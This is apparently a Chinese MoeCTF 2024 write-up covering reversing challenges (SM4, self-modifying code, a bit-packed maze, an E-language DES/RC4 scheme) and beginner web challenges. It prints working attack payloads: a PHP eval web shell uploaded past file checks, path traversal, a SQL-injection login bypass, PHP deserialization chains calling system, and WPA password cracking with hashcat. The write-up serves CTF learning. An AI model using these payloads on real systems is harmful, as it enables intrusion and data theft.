        if insn==0:
            flag+=chr(((store+256-32)%256)^202)

    print(flag[::-1])
decode_flag()
```

![image-20240828174652247](https://oss.n0o0b.com/img/202408281746427.png)

### sm4

> 你说的对，但是《sm4》是中国国家密码管理局发布的一种分组密码算法，也被称为国密 SM4 算法。 它是一种对称加密算法，用于替代 DES 和 AES 等传统的对称加密算法，算法在一个被称作「国家密码管理局」的幻想地方被发明，在这里，被管理局选中的密码将被授予「国密」，导引商业之力。你将扮演一位名为「Reverser」的神秘角色，在自由汇编语言的旅行中邂逅性格各异、能力独特的汇编指令们，和他们一起击败sm4，找回失散的flag——同时，逐步发掘「moectf」的真相。

flag长度为48，key为`thekeytosomethin`，Data_plain储存输入

![image-20240904203853569](https://oss.n0o0b.com/img/202409042039746.png)

动态调试，打个断点，cyclic随机48个字符，其`\0`结尾会覆盖掉key的第一个字符t，相当于key为`\x00hekeytosomethin`

![image-20240904204058779](https://oss.n0o0b.com/img/202409042040899.png)

本来想搓脚本解，但发现enc赋值完紧跟decode函数，对encode_Result(储存在栈中62FDD0地址)进行解密，再接着输出decode_Result即最初我们输入的48个随机字符(hex)，如果我们修改decode_fun的第三个参数为encode_Result为enc呢？不就可以直接对enc解密并输出了

![image-20240904213131453](https://oss.n0o0b.com/img/202409042131577.png)

62FD20地址储存**enc**密文

62FD50地址储存**Data_plain**，即输入内容

62FD80地址储存**key**

62FD90地址储存**decode_Result**

![image-20240904215334143](https://oss.n0o0b.com/img/202409042153273.png)

62FDD0地址储存**encode_Result**

![屏幕截图 2024-09-04 212333](https://oss.n0o0b.com/img/202409042216140.png)

在程序运行完地址402258 `lea rcx,qword ptr ss:[rbp+50]`指令，即取**encode_Result**地址`62FDD0`存入rcx寄存器，此时相当于对下面的decode_fun函数传参encode_Result

![屏幕截图 2024-09-04 220042](https://oss.n0o0b.com/img/202409042202409.png)

此时将rcx寄存器值改为**enc**栈地址即`62FD20`，接下来将对**enc**密文解密

![屏幕截图 2024-09-04 212325](https://oss.n0o0b.com/img/202409042213393.png)

在printf打断点即可输出对enc的解密

![image-20240904215316633](https://oss.n0o0b.com/img/202409042153901.png)

### SMCProMax

> SMC 是一种程序行为，指的是运行时程序自己修改自己，这给静态逆向造成了不少麻烦…

md，这题给我哭死，你说考SMC吧，怎么还整上汇编陷阱了，害我debug好久，真豪吃😋

SMC保护，简单来说，就是执行的指令被加密了，要通过执行程序过程中对其解密，才能正常执行，否则反汇编时只是一段加密数据

以下反编译对其解密的代码，很显然是将每字节和0x90进行异或

![image-20240916021653775](https://oss.n0o0b.com/img/202409160216915.png)

其实有两种方法，一种是静态解密数据，另一种是动态，这题让我两种都赤上辣

对`loc_40105E`-`byte_401427`地址进行异或解密，即如下

![image-20240916022509491](https://oss.n0o0b.com/img/202409160225687.png)

我们手动解密一下，shift+F12执行以下代码

```python
from idaapi import*
addr=0x40105E
while addr!=0x401427:
    byte=get_byte(addr)^0x90
    print(hex(addr),byte)
    patch_byte(addr,byte)
    addr+=1
```

执行后，自动转换成汇编

![image-20240916022553223](https://oss.n0o0b.com/img/202409160225375.png)

在`00401062`处摁p创建函数，这样我们就可以愉快的F5反编译了

![image-20240916022805159](https://oss.n0o0b.com/img/202409160228304.png)

反编译，眼花缭乱，分析可以发现是对每四个字符进行32轮加密，最后与密文比较，其中每轮加密中，为正(即首位为0)进行位左移操作，为负(即首位为1)则抛弃首位1，进行左移，再进行异或。

![image-20240916022919445](https://oss.n0o0b.com/img/202409160229595.png)

再分析，由于无论正负都进行左移操作，这样末尾必定是0，而异或的数0xC4F3B4B3未位为1，异或同0异1，借此，便可以进行条件判断进行逆向

![image-20240916023933731](https://oss.n0o0b.com/img/202409160239882.png)

异或总是伴随着失最高位1进行的，因此在逆向过程中，要进行补最高位

```python
def decode(n):
    for i in range(32):
        if n % 2 == 1:
            n = ((n ^ 0xC4F3B4B3) >> 1) + 2 ** 31
        else:
            n >>= 1
        n &= 0xFFFFFFFF
    string_value = n.to_bytes(4, byteorder='little').decode('ascii')
    print(string_value,end="")
enc= [0x7A5FB55E,0xE2C3D742,0x9A6A18E5, 0xAB70ACD0,0x52C815D,0x3AD70A82,0x398E5EAA,0xFC4A5AF,0xB0011361,0xCECDD9C3]
for i in enc:
    decode(i)
```

![image-20240916024521163](https://oss.n0o0b.com/img/202409160245282.png)

提交发现flag不对

找半天原因，动调半天，发现是`0x3AD70A82`密文判断出错，一开始找到`0x4876765f`传进ebp-24怎么变成`0x5a76765f`，edit以后发现都判断通过了，继续探索发现栈中储存输入的flag`H`被替换成了`%`，可以肯定这个位置被替换或者运算掉了。

![image-20240916024858868](https://oss.n0o0b.com/img/202409160248016.png)

盯着这个位置动调发现原来在这个地方做了手脚

```assembly
add		ebx,17h
xor		byte ptr[ebx],12h
pop		ebx
```

![屏幕截图 2024-09-16 020532](https://oss.n0o0b.com/img/202409160257690.png)

其实在反编译时也是能看到这段操作的

![image-20240916030043594](https://oss.n0o0b.com/img/202409160300711.png)

![image-20240916021001284](https://oss.n0o0b.com/img/202409160210464.png)

### BlackHole

> VMProtect？丸辣！！等等，里面怎么有一张纸条？

多出这种简单题，爱赤

提示很明显了

![image-20240917223309550](https://oss.n0o0b.com/img/202409172233821.png)

爆破

```python
import ctypes
import string

def brute_force_flag():
    prefix = "moectf{"
    eighth_char = 'c'
    thirteenth_char = 'm'
    letters = string.ascii_lowercase  # 小写字母集
    digits = string.digits  # 数字集
    for ninth_char in letters:
        for tenth_char in digits:
            for eleventh_char in letters:
                for twelfth_char in letters:
                    for fourteenth_char in digits:
                        # 拼接成完整的 flag，注意双花括号来转义 '}'
                        flag = f"{prefix}{eighth_char}{ninth_char}{tenth_char}{eleventh_char}{twelfth_char}{thirteenth_char}{fourteenth_char}}}"
                        flag_bytes = flag.encode('utf-8')
                        flag_len = len(flag_bytes)
                        result = check_flag_func(flag_bytes, flag_len)
                        if result==1:
                            print("flag=",flag)

dll = ctypes.WinDLL("./you_cannot_crack_me.vmp.dll")

check_flag_func = dll.checkMyFlag
check_flag_func.argtypes = [ctypes.c_char_p, ctypes.c_size_t]
check_flag_func.restype = ctypes.c_int

brute_force_flag()
```

![image-20240917223551266](https://oss.n0o0b.com/img/202409172235398.png)

## week 5

### Cython-Strike: Bomb Defusion

> 《Counter-Strike 2》是一款风靡全球的第一人称射击游戏，在这里，你将以反恐精英的身份参与对局，从无线电中得知队友在B区发现了恐怖分子安放的炸弹，作为全队唯一一个手枪局起烟钳的瘤子，你的任务是迅速拆除它，并获取隐藏在炸弹中的机密情报(flag)！

pip装一下模块

> 需要python3.12版本
>
> ![image-20240907201251232](https://oss.n0o0b.com/img/202409072012357.png)

```cmd
pip3.12 install bomb_defuse-1.14-cp312-cp312-win_amd64.whl
```

查看`bomb_defuse`模块有什么用法

要输入密码获得flag

![image-20240907175206414](https://oss.n0o0b.com/img/202409071752547.png)

DefuseKit类提供一个read_memory方法，可以读内存

![image-20240907175256155](https://oss.n0o0b.com/img/202409071752300.png)

ida反编译了一下pyc没什么发现

![image-20240907200943982](https://oss.n0o0b.com/img/202409072009095.png)

那我们读内存数据试试

```python
import bomb_defuse

bomb=bomb_defuse.Bomb()
reader = bomb_defuse.DefuseKit(bomb)
start=0x0
while 1:
    try:
        print(chr(int(reader.read_memory(start),16)),end='')
    except:
        pass
    start+=1
```

![image-20240907175904922](https://oss.n0o0b.com/img/202409071759099.png)

得到

```
#deie MAX_ 0xffffffunsignd int ma;int pant_bb(unsigned int input){if input <= MAX_) {ma = input;rurn 0;} ese{retn -1;} }void explde_bmoid){void defe_mb(vid){}check_pd(unsgnedint inu){if(input> MAX_){explode_bb();}if((int ^ ma == 114) && (input << (ma % 5) + 1 == 60578736)){defuse_bb();rurn}explode_bb();retu;}
```

数据有缺失，让AI复原一下

```c
#define MAX_ 0xFFFFFF  // 定义最大值
unsigned int ma;       // 定义一个全局变量 ma

// 函数：设置 ma 的值，如果 input 小于等于 MAX_，返回 0，否则返回 -1
int plant_bomb(unsigned int input) {
    if (input <= MAX_) {
        ma = input;
        return 0;
    } else {
        return -1;
    }
}

// 函数：模拟爆炸操作
void explode_bomb() {
    // 实现省略，假设这是爆炸的逻辑
}

// 函数：模拟拆除炸弹的操作
void defuse_bomb() {
    // 实现省略，假设这是拆除炸弹的逻辑
}

// 函数：检查输入是否合法
void check_pwd(unsigned int input) {
    // 如果输入超过 MAX_，触发爆炸
    if (input > MAX_) {
        explode_bomb();
    }

    // 检查逻辑条件是否满足
    if ((input ^ ma) == 114 && (input << ((ma % 5) + 1)) == 60578736) {
        defuse_bomb();
        return;
    }

    // 如果条件不满足，触发爆炸
    explode_bomb();
    return;
}
int main(){
    set_ma(7355608);
    cin>>input;
    check_input(input);

}
```

~~这个判断逻辑我是真没整明白，plant_bomb下包以后ma应该等于input，拆包条件`(input ^ ma) == 114`岂不是无解？也不知道ma是不是指mask属性~~ai给(input ^ ma == 114)加上括号了，可恶。c语言中 == 优先级应该大于 ^

所幸，如果看后一个条件`input << ((ma % 5) + 1)) == 60578736`，`ma % 5+1`一共就1、2、3、4、5这几种可能，再加上后4bit都是0，<< 5排除，如果按照mask为7355608的话那应当<< 4，也就是说后4bit都是运算得到的0

![image-20240907195701897](https://oss.n0o0b.com/img/202409071957015.png)

![image-20240907200132071](https://oss.n0o0b.com/img/202409072001203.png)

逆向得input=3786171

![image-20240907200323878](https://oss.n0o0b.com/img/202409072003989.png)

Counter-Terrorist Win!

![image-20240907200420572](https://oss.n0o0b.com/img/202409072004691.png)

### ezMAZE

> cfbb刚刚写完了他的数据结构实验作业就被拖过来出题了，由于刚刚好写了深搜和广搜的代码，于是即兴出了本题。

upx先脱壳

![image-20240915024832245](https://oss.n0o0b.com/img/202409150248383.png)

ida打开，分析发现是个迷宫题

一开始以为动调能出flag

![image-20240915014845040](https://oss.n0o0b.com/img/202409150148169.png)

![屏幕截图 2024-09-13 200000](https://oss.n0o0b.com/img/202409150149325.png)

![屏幕截图 2024-09-13 200027](https://oss.n0o0b.com/img/202409150149943.png)

![屏幕截图 2024-09-13 200408](https://oss.n0o0b.com/img/202409150149273.png)

flag错误，是我想的太简单了，看来不能走捷径

详细分析代码

scanf 1176次操作(wasd)

![image-20240915015402839](https://oss.n0o0b.com/img/202409150154972.png)

条件判断出flag

![image-20240915015655719](https://oss.n0o0b.com/img/202409150156843.png)

康康`sub_1400010C0`是啥，果然通过传参的a1加密组合其他字符串生成flag，而上图传参`byte_140005480`恰好是上上图scanf的东西

![image-20240915015748907](https://oss.n0o0b.com/img/202409150157038.png)

switch进行每一步操作的分类判断

![image-20240915020240632](https://oss.n0o0b.com/img/202409150202790.png)

wasd的前者是不出界判断，后者`sub_140001190`就比较重要了，还好我的实验作业写过五子棋，一眼看出这些参数是对当前移动位置的判断

进去深探一下，比较复杂，不过可以根据if判断这是一个80*56的迷宫。`byte_140005000`显然就是我心心念念的迷宫了，对于其脚本计算看似复杂

![image-20240915020855546](https://oss.n0o0b.com/img/202409150208687.png)

那就先看看`byte_140005000`吧，并非像单字节0、1那样储存

![image-20240915021313166](https://oss.n0o0b.com/img/202409150213351.png)

或许是二进制数储存？有可能

> n dup(m)指m重复n次

![image-20240915021535878](https://oss.n0o0b.com/img/202409150215027.png)

回到刚才被引用的地方，发现角标实际上对二进制位的计算

![image-20240915020855546](https://oss.n0o0b.com/img/202409150208687.png)

详细展开，对于`10 * a2 - 10 + (a1 - 1) / 8`，a1为横坐标，a2为纵坐标，80*56，一个字节八位，对于`10 * a2 - 10`，通过`纵坐标`*10-10，看出十个字节一行，`(a1 - 1) / 8`确定在第几字节内

`(1 << (7 - (a1 - 1) % 8)) | v3`恒为1，即将该位置设为墙(1)，不可折回

`((int)v3 >> (7 - (a1 - 1) % 8)) & 1`中`& 1`无意义，`((int)v3 >> (7 - (a1 - 1) % 8))`进行定位字节取位操作

上述操作，按位取当前位置标志，0为通路，1为墙，所经设为1

shift+F2运行python脚本

```python
from idaapi import *
bytes_addr = 0x140005000
bytes_size = 560
data = get_bytes(bytes_addr,bytes_size)

L = [bin(ch)[2:].rjust(8, '0') for ch in data]
cnt=0
h=1
for i in range(1,81):
    if i >= 10:
        print(i,end='')
        continue
    print(i,end=' ')
print()
for s in L:
    cnt+=1

    for i in s:
        print (i,end=' ')
    if cnt%10==0:
        print(' '+str(h))
        h+=1
```

![image-20240914164546751](https://oss.n0o0b.com/img/202409141645975.png)

md真大，手撸撸到死

不是哥们，怎么骂人呢

![image-20240914185424974](https://oss.n0o0b.com/img/202409141854097.png)

原来骂的不是我

![image-20240915011102615](https://oss.n0o0b.com/img/202409150144222.png)

原来这就是彩蛋

BFS，上payload

```python
from collections import deque
bytes_addr = 0x140005000
bytes_size = 560
data = get_bytes(bytes_addr,bytes_size)
datalist = [bin(ch)[2:].rjust(8, '0') for ch in data]
def xx(data):
    maze = [[0] * 100 for _ in range(100)]
    cnt=0
    h=0
    for bytes in data:
        if cnt%10==0:
            l=1
            h+=1
        cnt+=1

        for i in bytes:
            maze[h][l]=int(i)
            l+=1
    return maze
maze=xx(datalist)
for i in maze:
    print(i)
print(maze[55][76])
directions = {
    'w': (-1, 0),  # 上
    'a': (0, -1),  # 左
    's': (1, 0),   # 下
    'd': (0, 1)    # 右
}

# BFS 寻找最短路径
def bfs(start, end, maze):
    queue = deque([start])
    visited = set()
    visited.add(start)
    parent = {start: None}  # 用来存储父节点，方便之后回溯路径

    while queue:
        current = queue.popleft()
        if current == end:
            break  # 找到终点，停止搜索

        for move, (dy, dx) in directions.items():
            next_pos = (current[0] + dy, current[1] + dx)
            if 0 <= next_pos[0] < len(maze) and 0 <= next_pos[1] < len(maze[0]) and maze[next_pos[0]][next_pos[1]] == 0:
                if next_pos not in visited:
                    visited.add(next_pos)
                    queue.append(next_pos)
                    parent[next_pos] = (current, move)

    # 回溯路径
    path = []
    step = end
    while step != start:
        step, move = parent[step]
        path.append(move)

    return ''.join(reversed(path))

start = (2, 2)
end = (55, 75)
path = bfs(start, end, maze)
print(path)
```

![image-20240915014731927](https://oss.n0o0b.com/img/202409150147094.png)

![image-20240915014743483](https://oss.n0o0b.com/img/202409150147647.png)

### 特工luo: 闻风而动

> 在一个宁静的夏夜，网络安全特工luo接到了一通紧急电话。电话那头，是他的上司——张，一位冷静而有威望的领导者。上司的声音充满了紧张与严肃：“Luo，我们的MOECTF比赛正受到黑客LQ和他的团队的威胁。他们企图通过破坏比赛，窃取参赛者的个人信息，并扰乱整个网络安全社区的秩序。” Luo意识到情况的严重性，立刻启程前往MOECTF的总部。他身穿一身黑色战斗服，手中握着最先进的网络防护设备和工具，准备随时应对可能出现的危险。随着夜幕的降临，Luo默默地进入了总部，开始了他对比赛安全的全面检查…不料，竟在比赛服务器上发现了一些访问痕迹和残留的文件，并且Luo发现了黑客LQ在破解比赛基地的WIFI密码的时候留下来的抓包文件，由于服务器的密码是和WIFI密码有一定的对应关系的，聪明的黑客LQ甚至留下了keygen来对Luo进行嘲讽…。
>
> - 提示： WIFI密码文本在`acdefghilmnoprsuvwxyz`里面找，8位
> - flag 在flag.fromserver中
> - 请注意，本系列题难度较大，新生请先完成所有简单及中等题目后再来尝试
> - 故事剧情纯属虚构，如有雷同，就是故意，你来打我啊（做不出来别打我）
> - 温馨提示：本题为Misc+Reverse混合类题目

对于`keygen.exe`验证长度，每个字符分别异或68, 29, 74, 7, 68, 73, 27, 94，起转换密钥作用

![image-20240922033717393](https://oss.n0o0b.com/img/202409220337573.png)

![image-20240922033845303](https://oss.n0o0b.com/img/202409220338488.png)

通过[hashcat hcxpcapngtool - advanced password recovery](https://hashcat.net/cap2hashcat/)在线导出`catflag.cap`为`.hc22000`格式

根据限制条件hashcat爆破wifi密码

```powershell
./hashcat -m 22000 -a 3 1964509_1727023344.hc22000 ?1?1?1?1?1?1?1?1 --custom-charset1=hilmnoprsuvwxyz
```

还得是4090，爆破挺快的，pwd：pzyisxnn

![image-20240923014746938](https://oss.n0o0b.com/img/202409230147117.png)

根据提示，用`keygen.exe`将WiFi密码转换成对应加密key：4g3n71u0

服务端端口19731

![image-20240922043547226](https://oss.n0o0b.com/img/202409220435414.png)

![image-20240922043519595](https://oss.n0o0b.com/img/202409220435785.png)

nc监听，客户端连接，cmd发送数据，客户端接收数据后加密储存在flag.fromserver中

![image-20240922043737297](https://oss.n0o0b.com/img/202409220437498.png)

经测试发现，服务端开放端口，输入正确flag，客户端对ip地址进行请求，获取传输信息储存于flag.fromserver

仔细观察和调试反编译代码，发现cli端和srv端存在相似的加密

![image-20240922044121093](https://oss.n0o0b.com/img/202409220441289.png)

![image-20240924010546481](https://oss.n0o0b.com/img/202409240105715.png)

以下一段完全相同，但其参数不同进入不同的加密（上图第九个参数）

![image-20240924010610058](https://oss.n0o0b.com/img/202409240106233.png)

深入观察sub_45F630发现有点像DES加密，最有可能的ECB模式经测试发现都不对

> 输入长度66字符串，nc请求定向至文件，与程序外部加密对比

后看到这篇文章[易语言支持库内加密数据的DES算法的分析 - Ah, I see! (monvvv.github.io)](https://monvvv.github.io/2019/10/09/A-weird-way-of-DES-implementation-of-Elang.html)，原来易语言和常规DES加密不太一样

该程序使用的易语言加密模块有两种加密方式，DES和RC4

![image-20240924011718405](https://oss.n0o0b.com/img/202409240117542.png)

在crv服务端为具有易语言特性的DES加密，key为`4g3n71u0`

![image-20240924012139687](https://oss.n0o0b.com/img/202409240121819.png)

在cli客户端(数据接收方)为RC4加密，key为`flag.fromserver`

![image-20240924011907899](https://oss.n0o0b.com/img/202409240119038.png)

易语言逆向解密

> 需要相应模块

```
.版本 2
.支持库 dp1

.程序集 程序集1

.子程序 _启动子程序, 整数型, , 本子程序在程序启动后最先执行

输出调试文本 (字节集到十六进制 (解密数据 (到字节集 (解密数据 (到字节集 (还原为字节集 (“c3a5b9d97da76bb3d703235f0357b325d061e9f9606727078d0cff0144c647b88e5b926e7e309336095ede1570d02284f33e60621edcbed29e52df72b78829b64af9ac9f683f1f22”)), “flag.fromserver”, 2)), “4g3n71u0”, 1)))
返回 (0)  ' 可以根据您的需要返回任意数值
```

![image-20240924012528866](https://oss.n0o0b.com/img/202409240125092.png)

拿下flag

![image-20240924012613585](https://oss.n0o0b.com/img/202409240126765.png)

或者使用python解密

> monvvv师傅文章中的python实现易语言DES有一点小问题，需要修改

```python
from Crypto.Cipher import DES,ARC4
import struct

def rc4_decrypt(ciphertext):
    key = b'flag.fromserver'
    rc4 = ARC4.new(key)
    decrypted_data = rc4.decrypt(ciphertext)
    return decrypted_data

def reverse_bytes(b):
    assert type(b) == bytes
    ba = bytearray(b)
    for i in range(0, len(b)):
        ba[i] = int(format(b[i], '0>8b')[::-1], 2)
    return bytes(ba)

def get_new_key(key):
    ba = bytearray(8)
    i = 0
    for b in key:
        ba[i] = b ^ ba[i]
        i = i + 1 if i < 7 else 0  #该处8改成7
    return bytes(ba)

# zero padding
def padding(d):
    ba = bytearray(d)
    while len(ba) % 8 != 0:
        ba.append(0)

    return bytes(ba)

def append_len(d):
    assert type(d) == bytes
    length = struct.pack('<L', len(d))

    return bytes(length + d)

def remove_len(d):
    assert type(d) == bytes
    return d[4:]

def e_des_encrypt(plain, key):
    des = DES.new(reverse_bytes(get_new_key(key)), DES.MODE_ECB)
    return des.encrypt(padding(append_len(plain)))

def e_des_decrypt(raw, key):
    des = DES.new(reverse_bytes(get_new_key(key)), DES.MODE_ECB)
    t = des.decrypt(raw)
    return remove_len(t)

with open('flag', 'rb') as file:
    enc = file.read()
    dec1=rc4_decrypt(enc)
    print(dec1)
    key = b'4g3n71u0'
    dec2 = e_des_decrypt(dec1, key)
    print(dec2)
```

![image-20240924013649065](https://oss.n0o0b.com/img/202409240136277.png)

> 不得不吐槽两句，这易语言软件要花钱，论坛注册要花钱，下载也花钱，有点逆天

# web

## 垫刀之路

### 垫刀之路01: MoeCTF？启动！

> 欢迎来到垫刀之路
>
> > 垫刀之路也是出到了七道题，感谢大家的一路陪伴。如果后面来比赛的师傅感觉题目做不下去了，可以来垫刀之路试炼一下哦！
>
> 为了方便各位 web 手在做各种精品题的时候可以享受更平滑的难度曲线，我们特意开启了一个 web 系列：垫刀之路。
>
> 垫刀之路将会混杂在普通的 web 题当中，考点单一，引导充足，难度十分简单。它将为你们之后做各种题进行垫刀。
>
> 在此系列的题目描述里，我会说明做此题前后的推荐题目，也就是说，垫刀之路的考点，完全可以作为之后做别的题目的前置知识，为精品题目垫刀
>
> 那么，现在享受垫刀之路的开始，非常简单哦！
>
> ---
>
> 本题可为以下题目垫刀：
>
> - 弗拉格之地的挑战
> - pop moe

`ls /`发现根目录有flag文件

![image-20240822173205322](https://oss.n0o0b.com/img/202408221732505.png)

提示在环境变量里

![image-20240822173357017](https://oss.n0o0b.com/img/202408221733112.png)

`set`查看环境变量，拿到flag

![image-20240822173458491](https://oss.n0o0b.com/img/202408221734628.png)

### 垫刀之路02: 普通的文件上传

> 垫刀之路02
>
> 映入眼帘的是一个文件上传的按钮。看来只要上传点木马什么的，就可以控制机器了吧。
>
> 也憋说题目简单，出题人出的可不容易，这前后端还真得临时现学咋写。
>
> 什么？你说 flag 找不到？我看你还没有做垫刀之路01 吧 : )
>
> ---
>
> 建议在做完以下题目后前来挑战：
>
> - 弗拉格之地的挑战
> - 垫刀之路01
>
> 本题可为以下题目垫刀：
>
> - pop moe

经典文件上传，无限制

上传一个php马

```php
<?php @eval($_POST['cmd']);?>
```

执行shell，同样在环境变量里，`set`或者`cat /etc/profile`获取环境变量信息

![image-20240822174925915](https://oss.n0o0b.com/img/202408221749034.png)

或者蚁剑连

![image-20240822175038070](https://oss.n0o0b.com/img/202408221750153.png)

![image-20240822175054373](https://oss.n0o0b.com/img/202408221750450.png)

### 垫刀之路03: 这是一个图床

> 垫刀之路03
>
> 为了保证服务器的安全，Sxrhhh 把文件上传的类型进行了限制，现在终于只能上传图片了。
>
> 但是百密必有一疏，相信你能找到成功把你木马上传上去的方法的。
>
> ---
>
> 建议在做完以下题目后前来挑战：
>
> - 垫刀之路02
>
> 本题可为以下题目垫刀：
>
> - 未知

前端限制，没啥用

![image-20240822175440700](https://oss.n0o0b.com/img/202408221754794.png)

上传个图片bp抓个包利用一下

![image-20240822181713878](https://oss.n0o0b.com/img/202408221817006.png)

改文件名和文件内容为

```cmd.php
<?php @eval($_POST['cmd']);?>
```

![image-20240822181845250](https://oss.n0o0b.com/img/202408221818372.png)

set查看flag

![image-20240822184541439](https://oss.n0o0b.com/img/202408221845568.png)

### 垫刀之路04: 一个文件浏览器

> 垫刀之路04
>
> Sxrhhh 做了一个文件浏览器，塞了很多东西进去。不知道你能不能从这一堆乱七八糟的文件里面，翻出你想要的 flag 呢？
>
> 注意：题目中有一些 readme 文件，我觉得你不应该错过。
>
> ---
>
> 本题无前置
>
> 本题可为以下题目垫刀：
>
> - moejail_lv1

发现是个目录文件查看器，path控制路径

![image-20240822184908198](https://oss.n0o0b.com/img/202408221849300.png)

`../`在linux中可以查看上级目录

看看根目录是否有flag

```
?path=../../../../flag
```

![image-20240822185157586](https://oss.n0o0b.com/img/202408221851689.png)

在`/tmp`目录下

![image-20240822185621799](https://oss.n0o0b.com/img/202408221856892.png)

### 垫刀之路05: 登陆网站

> 垫刀之路05
>
> 这是一个登陆页面。听说管理员叫 admin123 ，而且只要登陆成功，就会显示 flag 。可是，听管理员自己说，它自己的密码在密码强度检查器网站上，需要上百年才能被破译。那么，我们应该怎么登陆进去呢？
>
> ---
>
> 本题无前置
>
> 本题可为以下题目垫刀：
>
> - 电院_Backend

像这种php登录的题账号密码都以字符串存在数据库里的，一般是php+mysql

而验证时会执行类似如下**SQL语句**来判断正确与否

```php
"SELECT passwd FROM user WHERE username = 'admin' and passwd = '123456'; "
```

其中admin和123456即为我们输入的内容，这条语句会将我们输入的与数据库储存的信息进行对比，一致则返回真

而在sql语句中`#`代表注释，`'123'`代表字符串123

这样就可以在对sql语句进行注入，由于通常我们只能控制用户名和密码，在用户名填入万能密码`' or 1=1 #`，就会执行如下SQL语句

```sql
SELECT passwd FROM user WHERE username = '' or 1=1 #' and passwd = '';
```

可以看出**username**字段已经被闭合为空，但后面跟的`or 1=1`保证了到目前为止返回为真，接着`#`注释掉后面and语句，至此整条语句为真

![image-20240822191733513](https://oss.n0o0b.com/img/202408221917629.png)

或

![image-20240822200003259](https://oss.n0o0b.com/img/202408222000367.png)

### 垫刀之路06: pop base mini moe

> 垫刀之路06
>
> pop moe 青春版 不是么?
>
> ---
>
> 建议在做完以下题目后再来挑战：
>
> - 弗拉格之地的挑战
>
> 本题可为以下题目垫刀：
>
> - pop moe

```php
<?php

class A {
    // 注意 private 属性的序列化哦
    private $evil;

    // 如何赋值呢
    private $a;

    function __destruct() {
        $s = $this->a;
        $s($this->evil);
    }
}

class B {
    private $b;

    function __invoke($c) {
        $s = $this->b;
        $s($c);
    }
}

 if(isset($_GET['data']))
 {
     $a = unserialize($_GET['data']);
 }
 else {
     highlight_file(__FILE__);
 }
```

用不到B

```php
<?php

class A {
    // 注意 private 属性的序列化哦
    private $evil='set';

    // 如何赋值呢
    private $a='system';
}
echo urlencode(serialize(new A())); //像这种private或protected，加一层url编码
```

![image-20240822201352313](https://oss.n0o0b.com/img/202408222013459.png)

### 垫刀之路07: 泄漏的密码

> 垫刀之路07
>
> Sxrhhh 正在使用 Flask 编写网站服务器，不慎泄漏了 PIN 码 是时候给他一个乱用调试模式的教训了。
>
> ---
>
> 敬请期待联动考点!!
>
> > 说句心里话：原计划四五道题的垫刀之路也是不知不觉出到了七道，正好和 *弗拉格之地的挑战* 凑个对。这里感谢大家对垫刀之路的一路陪伴，如果没有其他情况，这应该就是最后一道了。收拾好心情，我们将会在第三周放出更精品，更有挑战性的题目（其实也不难哦）

我的评价是，迷你ISCC-Flask中的pin值计算

直接给了pin 343-955-207

![image-20240822202518754](https://oss.n0o0b.com/img/202408222025826.png)

访问`/console`路由，执行python代码，os模块中popen函数为命令执行函数

![image-20240822203409580](https://oss.n0o0b.com/img/202408222034663.png)

## week 1

### 弗拉格之地的入口

访问/robots.txt君子协议

![image-20240810165738593](https://oss.n0o0b.com/img/202408101657634.png)

找到不让君子访问的路由`/webtutorEntry.php`，可我不是君子

![image-20240810165836686](https://oss.n0o0b.com/img/202408101658726.png)

### http

根据提示加改http头

![image-20240810171153615](https://oss.n0o0b.com/img/202408101711804.png)

### ProveYourLove

> 都七夕了，怎么还是单身狗丫？快拿起勇气向你 **crush** 表白叭，300份才能证明你的爱！
>
> ---
>
> > 【七夕限定7分】拿不到就收下我的祝福吧：**愿你和自己的幸福不期而遇！**
> > Actually your love still needs to be proven.💔💘
>
> ---
>
> （暑假实践一下叭~ 😄）

发现不能重复提交

![image-20240810165127646](https://oss.n0o0b.com/img/202408101651911.png)

明显前端检测

![image-20240810165108469](https://oss.n0o0b.com/img/202408101651515.png)

bp抓个包爆破

![image-20240810165225377](https://oss.n0o0b.com/img/202408101652450.png)

flag:
Qixi_flag: moeCTF{Happy_Chin3s3_Va13ntin3’s_Day_Baby.}

![image-20240810165255241](https://oss.n0o0b.com/img/202408101652544.png)

### 弗拉格之地的挑战

![image-20240810140458658](https://oss.n0o0b.com/img/202408101404711.png)

拿到flag1：bW9lY3Rm和下一个路由/flag2hh.php

![image-20240810140630168](https://oss.n0o0b.com/img/202408101406213.png)

flag2：e0FmdEV和/flag3cad.php

传入a和b发现需要身份认证，不是`Authentication`头

![image-20240810141023580](https://oss.n0o0b.com/img/202408101410644.png)

源代码中提示cookie

![image-20240810141841676](https://oss.n0o0b.com/img/202408101418718.png)

![image-20240810141856992](https://oss.n0o0b.com/img/202408101418063.png)

flag3: yX3RoMXN

加上Referer头

![image-20240810142229687](https://oss.n0o0b.com/img/202408101422780.png)

没有9

![image-20240810143115339](https://oss.n0o0b.com/img/202408101431387.png)

查看前端代码

![image-20240810143032999](https://oss.n0o0b.com/img/202408101430050.png)

给他加个9

![image-20240810143259989](https://oss.n0o0b.com/img/202408101433037.png)

控制台拿到flag4: fdFVUMHJ和/flag5sxr.php路由

![image-20240810143719781](https://oss.n0o0b.com/img/202408101437815.png)

前端阻止提交**I want flag**

![image-20240810145640299](https://oss.n0o0b.com/img/202408101456348.png)

不走js了，手动提交，拿到**flag5: fSV90aDF**和下一个路由**/flag6diw.php**

![image-20240810145754964](https://oss.n0o0b.com/img/202408101457056.png)

```php
<?php
highlight_file("flag6diw.php");
if (isset($_GET['moe']) && $_POST['moe']) {
    if (preg_match('/flag/', $_GET['moe'])) {
        die("no");
    } elseif (preg_match('/flag/i', $_GET['moe'])) {
        echo "flag6: xxx";
    }
}
```

正则双`/`后跟`i`是匹配大小写，get传参大写绕过**死亡die**，拿到**flag6: rZV9VX2t**和**flag7fxxkfinal.php**

![image-20240810150118863](https://oss.n0o0b.com/img/202408101501930.png)

在**/**根目录下

![image-20240810150755406](https://oss.n0o0b.com/img/202408101507457.png)

拿到最后一个**flag：rbm93X1dlQn0=**

![image-20240810150759540](https://oss.n0o0b.com/img/202408101507582.png)

### pop moe

```php
<?php

class class000 {
    private $payl0ad = 0;
    protected $what;

    public function __destruct()
    {
        $this->check();
    }

    public function check()
    {
        if($this->payl0ad === 0)
        {
            die('FAILED TO ATTACK');
        }
        $a = $this->what;
        $a();
    }
}

class class001 {
    public $payl0ad;
    public $a;
    public function __invoke()
    {
        $this->a->payload = $this->payl0ad;
    }
}

class class002 {
    private $sec;
    public function __set($a, $b)
    {
        $this->$b($this->sec);
    }

    public function dangerous($whaattt)
    {
        $whaattt->evvval($this->sec);
    }

}

class class003 {
    public $mystr;
    public function evvval($str)
    {
        eval($str);
    }

    public function __tostring()
    {
        return $this->mystr;
    }
}

if(isset($_GET['data']))
{
    $a = unserialize($_GET['data']);
}
else {
    highlight_file(__FILE__);
}
```

```php
